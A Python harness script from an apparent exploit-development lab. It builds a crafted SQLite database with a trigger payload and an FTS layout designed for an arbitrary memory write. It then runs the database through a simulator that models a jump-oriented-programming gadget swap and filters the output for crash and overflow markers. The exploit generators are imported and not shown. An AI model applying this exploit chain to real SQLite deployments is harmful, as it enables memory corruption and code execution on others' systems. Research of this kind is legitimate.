#!/usr/bin/env python3
"""run_dyn.py - jop-lab: run the arb-write dynamic montage (fce5 bin 1024 +
runtime payload in the VACUUM trigger) through sim_jop, with the simulated
xFree->gadget swap armed after the write.

Builds the same DB as agents/arb-write/exp_dyn.py (imports gen_pw /
gen_dyn_fce5 from agents/arb-write, read-only), then runs sim_jop with
NB_JOP_ARM=1 and prints the NBJOP_* / NBFTSTAB / NBSETCOOKIE lines.

usage: run_dyn.py [--tag jd] [--mode dyn] [--nrow 2] [--target 0x40]
                  [--marker 0x1234ABCD] [--kind write|write8|halt]
                  [--call 0|1] [--max 40] [--trace 1|0]
"""
import argparse, os, re, subprocess, sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, '..', '..'))
sys.path.insert(0, os.path.join(REPO, 'agents', 'arb-write'))
import gen_pw, gen_dyn_fce5  # noqa: E402

WORK = os.environ.get('WORK', '/tmp/jop-lab')
SIM = os.path.join(WORK, 'sim_jop')


def run(tag='jd', mode='dyn', nrow=2, target=0x40, marker=0x1234ABCD, kind='write',
        call=0, trace=1, mx=40, keep_env=None, extra_sql=None):
    src = os.path.join(WORK, 'src_%s.db' % tag)
    db = os.path.join(WORK, '%s.db' % tag)
    outdb = os.path.join(WORK, 'o%s.db' % tag)
    gen_pw.build(src, gen_dyn_fce5.placeholder_payload(301, kind), 42, 1016, None)
    gen_dyn_fce5.build(src, db, mode=mode, nrow=nrow, target=target, marker=marker, kind=kind)
    env = dict(os.environ, NB_JOP_ARM='1', NB_JOP_CALL=str(call), NB_JOP_TRACE=str(trace),
               NB_JOP_MAX=str(mx), NB_SETCOOKIE='1', NB_FTSTAB='1')
    if keep_env:
        env.update(keep_env)
    p = subprocess.run([SIM, 'run', db, outdb], capture_output=True, text=True, env=env, timeout=120)
    open(os.path.join(WORK, '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(WORK, '%s.out' % tag), 'w').write(p.stdout)
    print('=== %s (mode=%s nrow=%d target=%#x marker=%#x kind=%s call=%d) exit=%d' %
          (tag, mode, nrow, target, marker, kind, call, p.returncode))
    for l in (p.stdout + p.stderr).splitlines():
        if any(k in l for k in ('VACUUM main INTO', 'NBSETCOOKIE', 'NBFTSTAB_DUMP', 'NBJOP_',
                                'NBSEGV ', 'XZOVERFLOW', 'NBABORT')):
            print(' ', l[:260])
    return p


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('--tag', default='jd')
    ap.add_argument('--mode', default='dyn')
    ap.add_argument('--nrow', type=int, default=2)
    ap.add_argument('--target', type=lambda x: int(x, 0), default=0x40)
    ap.add_argument('--marker', type=lambda x: int(x, 0), default=0x1234ABCD)
    ap.add_argument('--kind', default='write')
    ap.add_argument('--call', type=int, default=0)
    ap.add_argument('--trace', type=int, default=1)
    ap.add_argument('--max', type=int, default=40)
    a = ap.parse_args()
    run(a.tag, a.mode, a.nrow, a.target, a.marker, a.kind, a.call, a.trace, a.max)
